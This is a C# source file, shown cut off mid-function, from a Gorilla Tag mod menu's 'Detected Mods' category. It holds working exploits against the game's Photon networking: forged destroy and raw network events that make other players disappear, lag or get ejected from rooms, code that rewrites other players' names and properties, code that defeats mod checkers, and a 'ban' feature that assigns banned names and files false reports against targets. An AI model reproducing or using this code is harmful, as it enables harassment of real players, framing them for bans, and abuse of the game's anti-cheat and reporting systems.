/*
 * ii's Stupid Menu  Modules/Categories/Detected.cs
 * A mod menu for Gorilla Tag with over 2000+ mods
 *
 * Copyright (C) 2026  Goldentrophy Software
 * https://tianjo.cc/goldentrophy/iis.Stupid.Menu
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */

using ExitGames.Client.Photon;
using GorillaGameModes;
using GorillaNetworking;
using Photon.Pun;
using Photon.Realtime;
using Photon.Voice;
using Photon.Voice.PUN;
using Photon.Voice.Unity;
using iiMenu.Core;
using iiMenu.Extensions;
using System;
using iiMenu.Libraries.Core;
using iiMenu.Libraries.Interface;
using iiMenu.Modules.Classes;
using iiMenu.Patches.Voice;
using System.Collections;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using UnityEngine;
using static iiMenu.Extensions.Players;
using static iiMenu.Frontend.Keyboard;
using static iiMenu.Frontend.Prompts;
using static iiMenu.Frontend.Settings;
using static iiMenu.Libraries.Audio.Sounds;
using static iiMenu.Libraries.Core.Assets;
using Hashtable = ExitGames.Client.Photon.Hashtable;
using Random = UnityEngine.Random;

namespace iiMenu.Modules.Categories
{
    public static class Detected
    {
        #region Settings
        public static Dictionary<VRRig, int> viewIdArchive = new Dictionary<VRRig, int>();

        public static float muteDelay;

        public static string name = "ii's Stupid Menu^2";

        private static float customPropertyDelay;

        private static float spazGamemodeDelay;

        public static bool moddedGamemode;
        #endregion

        #region Methods
        public static void EnterDetectedTab()
        {
            if (!allowDetected)
            {
                LoadSoundFromURL($"{PluginInfo.ServerResourcePath}/Audio/Menu/danger.ogg", "Audio/Menu/danger.ogg", clip => Play2DAudio(clip, buttonClickVolume / 10f));
                Prompt("The mods in this category are detected. <b>Unless you know what you're doing, you will get banned.</b> Are you sure you would like to continue?",
                    () =>
                    {
                        allowDetected = true; Manager.CurrentCategoryName = "Detected Mods";

                        Achievements.Unlock(new Achievements.Achievement
                        {
                            name = "Sinister",
                            description = "Open the \"Detected Mods\" category.",
                            icon = "Images/Achievements/sinister.png"

                        });
                    });
            }
            else Manager.CurrentCategoryName = "Detected Mods";
        }

        public static void Destroy(object target, Hashtable hashtable = null, RaiseEventOptions raiseEventOptions = null, int viewID = -1)
        {
            switch (target)
            {
                case VRRig rig:
                    if (hashtable == null)
                    {
                        PhotonView view = GetPhotonViewFromVRRig(rig);
                        hashtable = new Hashtable { { 0, viewID == -1 ? view.ViewID : viewID } };
                    }
                    raiseEventOptions ??= new RaiseEventOptions { TargetActors = new[] { rig.GetPlayer().ActorNumber } };
                    ManagerRegistry.NetworkingClient.OpRaiseEvent(PunEvent.Destroy, hashtable, raiseEventOptions, SendOptions.SendReliable);
                    break;
                case Player player:
                    hashtable ??= new Hashtable { { 0, player.ActorNumber } };
                    raiseEventOptions ??= new RaiseEventOptions { TargetActors = new[] { player.ActorNumber } };
                    ManagerRegistry.NetworkingClient.OpRaiseEvent(PunEvent.DestroyPlayer, hashtable, raiseEventOptions, SendOptions.SendReliable);
                    break;
                case GameObject _:
                    break;
            }
        }

        public static void QuarantineGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                PhotonView view = gunTarget.GetPhotonView();
                if (view != null)
                {
                    Destroy(gunTarget, new Hashtable
                    {
                        { 0, view.ViewID }
                    }, new RaiseEventOptions
                    {
                        TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                    });
                    foreach (VRRig rig in Players.ActiveRigs)
                    {
                        if (rig != gunTarget)
                        {
                            Destroy(rig, new Hashtable
                            {
                                { 0, rig.GetPhotonView().ViewID }
                            }, new RaiseEventOptions
                            {
                                TargetActors = new[] { gunTarget.GetPlayer().ActorNumber }
                            });
                        }
                    }
                }
            });
        }

        public static void QuarantineAll()
        {
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal())
                {
                    PhotonView view = rig.GetPhotonView();
                    if (view != null)
                    {
                        Destroy(rig, new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                        });
                        foreach (VRRig otherRig in Players.ActiveRigs)
                        {
                            if (otherRig != rig)
                            {
                                Destroy(otherRig, new Hashtable
                                {
                                    { 0, otherRig.GetPhotonView().ViewID }
                                }, new RaiseEventOptions
                                {
                                    TargetActors = new[] { rig.GetPlayer().ActorNumber }
                                });
                            }
                        }
                    }
                }
            }
        }

        public static void QuarantineAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();
            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }
            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig rig in nearbyPlayers)
                {
                    PhotonView view = rig.GetPhotonView();
                    if (view != null)
                    {
                        Destroy(rig, new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                        });
                        foreach (VRRig otherRig in Players.ActiveRigs)
                        {
                            if (otherRig != rig)
                            {
                                Destroy(otherRig, new Hashtable
                                {
                                    { 0, otherRig.GetPhotonView().ViewID }
                                }, new RaiseEventOptions
                                {
                                    TargetActors = new[] { rig.GetPlayer().ActorNumber }
                                });
                            }
                        }
                    }
                }
            }
        }

        public static void QuarantineOnTouch()
        {
            if (!Networking.InRoom) return;
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched())
                {
                    PhotonView view = rig.GetPhotonView();
                    if (view != null)
                    {
                        Destroy(rig, new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                        });
                    }
                    foreach (VRRig otherRig in Players.ActiveRigs)
                    {
                        if (otherRig != rig)
                        {
                            Destroy(otherRig, new Hashtable
                            {
                                { 0, otherRig.GetPhotonView().ViewID }
                            }, new RaiseEventOptions
                            {
                                TargetActors = new[] { rig.GetPlayer().ActorNumber }
                            });
                        }
                    }
                }
            }
        }

        public static void LeaderboardQuarantine()
        {
            foreach (var scoreboard in GorillaScoreboardTotalUpdater.allScoreboards.Where(scoreboard => scoreboard.buttonText.text.Contains("REPORT")))
                scoreboard.buttonText.text = scoreboard.buttonText.text.Replace("REPORT", "QUARANTINE");
            foreach (var line in GorillaScoreboardTotalUpdater.allScoreboardLines.Where(line => line.linePlayer != Networking.LocalPlayer))
            {
                PhotonView view = line.linePlayer.VRRig().GetPhotonView();

                if (line.reportInProgress)
                {
                    line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                    line.reportButton.isOn = true;
                    line.reportButton.UpdateColor();
                    if (view != null)
                    {
                        Destroy(line.linePlayer.VRRig(), new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                        });
                    }
                }
                if (!line.reportButton.isOn || !line.reportInProgress) continue;
                line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                line.reportButton.isOn = false;
                line.reportButton.UpdateColor();
                Destroy(line.linePlayer, new Hashtable
                {
                    { 0, view.ViewID }
                }, new RaiseEventOptions
                {
                    TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                });
                foreach (VRRig otherRig in Players.ActiveRigs)
                {
                    if (otherRig != line.linePlayer.VRRig())
                    {
                        Destroy(otherRig, new Hashtable
                        {
                            { 0, otherRig.GetPhotonView().ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = new[] { line.linePlayer.ActorNumber }
                        });
                    }
                }
            }
        }

        public static void GhostGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                PhotonView view = gunTarget.GetPhotonView();
                if (view != null)
                {
                    viewIdArchive[gunTarget] = view.ViewID;
                    Destroy(gunTarget, new Hashtable
                    {
                        { 0, view.ViewID }
                    }, new RaiseEventOptions
                    {
                        TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                    });
                }
            });
        }

        public static void GhostAll()
        {
            foreach (VRRig rig in Players.ActiveRigs)
            {
                try
                {
                    if (!rig.IsLocal())
                    {
                        PhotonView view = rig.GetPhotonView();

                        if (view != null)
                        {
                            viewIdArchive[rig] = view.ViewID;
                            int[] targets = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray();

                            Destroy(rig, new Hashtable
                            {
                                { 0, view.ViewID }
                            },
                            new RaiseEventOptions
                            {
                                TargetActors = targets
                            });
                        }
                    }
                }
                catch (System.Exception swallowed) { Logs.Debug(swallowed); }
            }
        }

        public static void GhostAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig rig in nearbyPlayers.ToList())
                {
                    PhotonView view = rig.GetPhotonView();

                    if (view != null)
                    {
                        viewIdArchive[rig] = view.ViewID;
                        int[] targets = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray();

                        Destroy(rig, new Hashtable
                        {
                            { 0, view.ViewID }
                        },
                        new RaiseEventOptions
                        {
                            TargetActors = targets
                        });
                        nearbyPlayers.Remove(rig);
                    }
                }
            }
        }

        public static void GhostOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && !viewIdArchive.ContainsKey(rig) && rig.IsBeingTouched())
                {
                    PhotonView view = rig.GetPhotonView();
                    if (view != null)
                    {
                        viewIdArchive[rig] = view.ViewID;
                        Destroy(rig, new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                        });
                    }
                }
            }
        }

        public static void LeaderboardGhost()
        {
            foreach (var scoreboard in GorillaScoreboardTotalUpdater.allScoreboards.Where(scoreboard => scoreboard.buttonText.text.Contains("REPORT")))
                scoreboard.buttonText.text = scoreboard.buttonText.text.Replace("REPORT", "GHOST");

            foreach (var line in GorillaScoreboardTotalUpdater.allScoreboardLines.Where(line => line.linePlayer != Networking.LocalPlayer))
            {
                if (line.reportInProgress)
                {
                    line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                    line.reportButton.isOn = true;
                    line.reportButton.UpdateColor();
                    PhotonView view = GetPhotonViewFromVRRig(line.linePlayer.VRRig());
                    if (view != null)
                    {
                        viewIdArchive[line.linePlayer.VRRig()] = view.ViewID;
                        Destroy(line.linePlayer.VRRig(), new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = PhotonNetwork.PlayerList.Where(p => p != view.Owner).Select(p => p.ActorNumber).ToArray()
                        });
                    }
                }

                if (!line.reportButton.isOn || !line.reportInProgress) continue;
                line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                line.reportButton.isOn = false;
                line.reportButton.UpdateColor();
                int viewID = viewIdArchive[line.linePlayer.VRRig()];
                Destroy(line.linePlayer.VRRig(), null, null, viewID);
            }
        }

        public static void RevertLeaderboard(string query)
        {
            foreach (var scoreboard in GorillaScoreboardTotalUpdater.allScoreboards.Where(scoreboard => scoreboard.buttonText.text.Contains(query)))
                scoreboard.buttonText.text = scoreboard.buttonText.text.Replace(query, "REPORT");

            foreach (GorillaPlayerScoreboardLine line in GorillaScoreboardTotalUpdater.allScoreboardLines)
            {
                line.SetReportState(false, GorillaPlayerLineButton.ButtonType.Cancel);
                line.reportButton.isOn = false;
                line.reportButton.UpdateColor();
            }
        }

        public static void LeaderboardMute()
        {
            if (Time.time > muteDelay)
            {
                muteDelay = Time.time + 0.15f;
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    if (!(!rig.IsLocal() && rig.muted))
                        continue;

                    try
                    {
                        Destroy(rig);
                    }
                    catch (System.Exception swallowed) { Logs.Debug(swallowed); }
                }
            }
        }

        public static void UnghostGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                int viewID = viewIdArchive[gunTarget];
                Destroy(gunTarget, null, null, viewID);
            });
        }

        public static void UnghostAll()
        {
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (viewIdArchive.TryGetValue(rig, out int viewID))
                    Destroy(rig, null, null, viewID);
            }
        }

        public static void UnghostAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig rig in nearbyPlayers)
                {
                    int viewID = viewIdArchive[rig];
                    Destroy(rig, null, null, viewID);
                }
            }
        }

        public static void UnghostOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (rig.IsBeingTouched() && viewIdArchive.ContainsKey(rig))
                {
                    int viewID = viewIdArchive[rig];
                    Destroy(rig, null, null, viewID);
                }
            }
        }

        public static void IsolateGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    bool includeLocal = !Manager.GetIndex("Isolate Others").enabled || !rig.IsLocal();
                    PhotonView view = GetPhotonViewFromVRRig(rig);
                    if (includeLocal && rig != gunTarget)
                    {
                        Destroy(rig, new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = new[] { gunTarget.GetPlayer().ActorNumber }
                        });
                    }
                }
            });
        }

        public static void IsolateAll()
        {
            foreach (VRRig rig in Players.ActiveRigs)
            {
                bool includeLocal = !Manager.GetIndex("Isolate Others").enabled || !rig.IsLocal();
                if (includeLocal)
                {
                    PhotonView view = GetPhotonViewFromVRRig(rig);
                    Destroy(rig, new Hashtable
                    {
                        { 0, view.ViewID }
                    }, new RaiseEventOptions
                    {
                        TargetActors = PhotonNetwork.PlayerList.Where(plr => plr.ActorNumber != view.Owner.ActorNumber).Select(plr => plr.ActorNumber).ToArray()
                    });
                }
            }
        }

        public static void IsolateAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig rig in nearbyPlayers)
                {
                    bool includeLocal = !Manager.GetIndex("Isolate Others").enabled || !rig.IsLocal();
                    if (includeLocal)
                    {
                        PhotonView view = GetPhotonViewFromVRRig(rig);
                        Destroy(rig, new Hashtable
                        {
                            { 0, view.ViewID }
                        }, new RaiseEventOptions
                        {
                            TargetActors = new[] { view.Owner.ActorNumber }
                        });
                    }
                }
            }
        }

        public static void IsolateOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && !viewIdArchive.ContainsKey(rig) && rig.IsBeingTouched())
                {
                    foreach (VRRig otherRig in Players.ActiveRigs)
                    {
                        bool includeLocal = !Manager.GetIndex("Isolate Others").enabled || !otherRig.IsLocal();
                        PhotonView view = GetPhotonViewFromVRRig(otherRig);
                        if (includeLocal && otherRig != rig)
                        {
                            Destroy(otherRig, new Hashtable
                            {
                                { 0, view.ViewID }
                            }, new RaiseEventOptions
                            {
                                TargetActors = new[] { rig.GetPlayer().ActorNumber }
                            });
                        }
                    }
                }
            }
        }

        public static void LagGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                Destroy(lockTarget.GetPhotonPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void LagAll()
        {
            foreach (var rig in Players.ActiveRigs.Where(rig => !rig.IsLocal()))
                Destroy(rig.GetPhotonPlayer());
        }

        public static void LagAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                    Destroy(nearbyPlayer.GetPhotonPlayer());
            }
        }

        public static void LagOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched())
                    Destroy(rig.GetPhotonPlayer());
            }
        }
        public static void MuteGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > muteDelay)
                {
                    Destroy(lockTarget.GetPhotonPlayer());
                    muteDelay = Time.time + 0.15f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void MuteAll()
        {
            if (!(Time.time > muteDelay)) return;
            foreach (var rig in Players.ActiveRigs.Where(rig => !rig.IsLocal()))
                Destroy(rig.GetPhotonPlayer());

            muteDelay = Time.time + 0.15f;
        }

        public static void MuteAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0 && Time.time > muteDelay)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    Destroy(nearbyPlayer.GetPhotonPlayer());
                    muteDelay = Time.time + 0.15f;
                }
            }
        }

        public static void MuteOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched() && Time.time > muteDelay)
                {
                    Destroy(rig.GetPhotonPlayer());
                    muteDelay = Time.time + 0.15f;
                }
            }
        }

        public static void PromptNameChange() =>
            Prompt("Would you like to set a name?", () => PromptSingleText("Please enter the name you'd like to use:", () => name = keyboardInput, "Done"));

        public static void ExilePlayer(int actorNumber)
        {
            RaiseEventOptions options = new RaiseEventOptions { TargetActors = new[] { actorNumber }, CachingOption = EventCaching.AddToRoomCacheGlobal };

            ManagerRegistry.NetworkingClient.OpRaiseEvent(202, null, options, SendOptions.SendReliable);
            ManagerRegistry.NetworkingClient.OpRaiseEvent(207, null, options, SendOptions.SendReliable);
            PhotonNetwork.OpRemoveCompleteCacheOfPlayer(actorNumber);
        }

        public static void ExileGun()
        {
            iiMenu.Modules.Classes.GunLibrary.Target(lockTarget =>
            {
                ExilePlayer(GetPlayerFromVRRig(lockTarget).ActorNumber);
            }, new iiMenu.Modules.Classes.GunLibrary.GunSettings { locks = true });
        }

        public static void ExileAll()
        {
            foreach (Player player in PhotonNetwork.PlayerListOthers)
                ExilePlayer(player.ActorNumber);
        }

        public static void ExileAura()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig vrrig in Players.ActiveRigs)
                if (!vrrig.IsLocal() && vrrig.Distance(References.LocalRig) < 4)
                    ExilePlayer(GetPlayerFromVRRig(vrrig).ActorNumber);
        }

        public static void ChangeNameGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                Hashtable hashtable = new Hashtable
                {
                    [ActorProperties.PlayerName] = name
                };
                PhotonNetwork.CurrentRoom.LoadBalancingClient.OpSetPropertiesOfActor(lockTarget.GetPlayer().ActorNumber, hashtable);
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void ChangeNameAll()
        {
            foreach (Player player in PhotonNetwork.PlayerListOthers)
            {
                Hashtable hashtable = new Hashtable
                {
                    [ActorProperties.PlayerName] = name
                };
                PhotonNetwork.CurrentRoom.LoadBalancingClient.OpSetPropertiesOfActor(player.ActorNumber, hashtable);
            }
        }

        public static void ChangeNameAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    Hashtable hashtable = new Hashtable
                    {
                        [ActorProperties.PlayerName] = name
                    };
                    PhotonNetwork.CurrentRoom.LoadBalancingClient.OpSetPropertiesOfActor(nearbyPlayer.GetPlayer().ActorNumber, hashtable);
                }
            }
        }

        public static void ChangeNameOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched())
                {
                    Hashtable hashtable = new Hashtable
                    {
                        [ActorProperties.PlayerName] = name
                    };
                    PhotonNetwork.CurrentRoom.LoadBalancingClient.OpSetPropertiesOfActor(rig.GetPlayer().ActorNumber, hashtable);
                }
            }
        }

        public static void BanGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                Hashtable hashtable = new Hashtable
                {
                    [ActorProperties.PlayerName] = References.Computer.anywhereTwoWeek[Random.Range(0, References.Computer.anywhereTwoWeek.Length)]
                };
                PhotonNetwork.CurrentRoom.LoadBalancingClient.OpSetPropertiesOfActor(lockTarget.GetPlayer().ActorNumber, hashtable);
                ManagerRegistry.MonkeAgent.SendReport("evading the name ban", lockTarget.GetPlayer().UserId, lockTarget.GetPlayer().NickName);
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void BanAll()
        {
            foreach (Player player in PhotonNetwork.PlayerListOthers)
            {
                Hashtable hashtable = new Hashtable
                {
                    [ActorProperties.PlayerName] = References.Computer.anywhereTwoWeek[Random.Range(0, References.Computer.anywhereTwoWeek.Length)]
                };
                PhotonNetwork.CurrentRoom.LoadBalancingClient.OpSetPropertiesOfActor(player.ActorNumber, hashtable);
                ManagerRegistry.MonkeAgent.SendReport("evading the name ban", player.UserId, player.NickName);
            }
        }
        public static void BypassModCheckersGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                customPropertyDelay = Time.time + 0.25f;

                var player = gunTarget.GetPhotonPlayer();
                if (player == null) return;

                if (player.CustomProperties == null || player.CustomProperties.Count == 0) return;

                Hashtable toRemove = new Hashtable();

                foreach (var key in from keyObj in player.CustomProperties.Keys.ToList() select keyObj?.ToString() into key where key != null where !key.Equals(PlayerConfig.Player_HasDoneTutorial) select key)
                    toRemove[key] = null;

                if (toRemove.Count > 0)
                    player.SetCustomProperties(toRemove);
            }, new GunLibrary.GunSettings { when = () => Time.time > customPropertyDelay });
        }

        public static void BypassModCheckersAll()
        {
            foreach (Player player in PhotonNetwork.PlayerList)
            {
                if (player == null) continue;

                if (player.CustomProperties == null || player.CustomProperties.Count == 0) return;

                Hashtable toRemove = new Hashtable();

                foreach (var key in from keyObj in player.CustomProperties.Keys.ToList() select keyObj?.ToString() into key where key != null where !key.Equals(PlayerConfig.Player_HasDoneTutorial) select key)
                    toRemove[key] = null;

                if (toRemove.Count > 0)
                    player.SetCustomProperties(toRemove);
            }
        }

        public static void BypassModCheckersAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count <= 0) return;
            foreach (var player in nearbyPlayers.Select(nearbyPlayer => nearbyPlayer.GetPhotonPlayer()).Where(player => player != null))
            {
                if (player.CustomProperties == null || player.CustomProperties.Count == 0) return;

                Hashtable toRemove = new Hashtable();

                foreach (var key in from keyObj in player.CustomProperties.Keys.ToList() select keyObj?.ToString() into key where key != null where !key.Equals(PlayerConfig.Player_HasDoneTutorial) select key)
                    toRemove[key] = null;

                if (toRemove.Count > 0)
                    player.SetCustomProperties(toRemove);
            }
        }

        public static void BypassModCheckersOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched())
                {
                    Player player = rig.GetPhotonPlayer();
                    if (player.CustomProperties == null || player.CustomProperties.Count == 0) return;

                    Hashtable toRemove = new Hashtable();

                    var keysToRemove = player.CustomProperties.Keys
                        .Select(keyObj => keyObj?.ToString())
                        .Where(key => key != null && !key.Equals(PlayerConfig.Player_HasDoneTutorial));

                    foreach (var key in keysToRemove)
                        toRemove[key] = null;

                    if (toRemove.Count > 0)
                        player.SetCustomProperties(toRemove);
                }
            }
        }

        public static void BreakModCheckersGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                customPropertyDelay = Time.time + 0.25f;

                Hashtable props = new Hashtable();
                foreach (string mod in Visual.modDictionary.Keys)
                    props[mod] = true;

                gunTarget.GetPhotonPlayer().SetCustomProperties(props);
            }, new GunLibrary.GunSettings { when = () => Time.time > customPropertyDelay });
        }

        public static void BreakModCheckersAll()
        {
            Hashtable props = new Hashtable();
            foreach (string mod in Visual.modDictionary.Keys)
                props[mod] = true;

            foreach (Player player in PhotonNetwork.PlayerList)
                player.SetCustomProperties(props);
        }

        public static void BreakModCheckersAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    Hashtable props = new Hashtable();
                    foreach (string mod in Visual.modDictionary.Keys)
                        props[mod] = true;

                    nearbyPlayer.GetPhotonPlayer().SetCustomProperties(props);
                }
            }
        }

        public static void BreakModCheckersOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched())
                {
                    Hashtable props = new Hashtable();
                    foreach (string mod in Visual.modDictionary.Keys)
                        props[mod] = true;

                    rig.GetPhotonPlayer().SetCustomProperties(props);
                }
            }
        }

        public static void GamemodeIncludeGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                customPropertyDelay = Time.time + 0.25f;

                Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, true } };
                gunTarget.GetPhotonPlayer().SetCustomProperties(props);
            }, new GunLibrary.GunSettings { when = () => Time.time > customPropertyDelay });
        }

        public static void GamemodeIncludeAll()
        {
            foreach (Player player in PhotonNetwork.PlayerList)
            {
                Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, true } };
                player.SetCustomProperties(props);
            }
        }

        public static void GamemodeIncludeAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (vrrig.Distance(References.LocalRig) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, true } };
                    nearbyPlayer.GetPhotonPlayer().SetCustomProperties(props);
                }
            }
        }

        public static void GamemodeIncludeOnTouch()
        {
            if (!Networking.InRoom) return;

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal() && rig.IsBeingTouched())
                {
                    Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, true } };
                    rig.GetPhotonPlayer().SetCustomProperties(props);
                }
            }
        }

        public static void GamemodeExcludeGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                customPropertyDelay = Time.time + 0.25f;

                Hashtable props = new Hashtable { { PlayerConfig.Player_HasDoneTutorial, false } };
                gunTarget.GetPhotonPlayer().SetCustomProperties(props);
            }, new GunLibrary.GunSettings { when = () => Time.time > customPropertyDelay });
        }

        public static void GamemodeExcludeAll()
        {
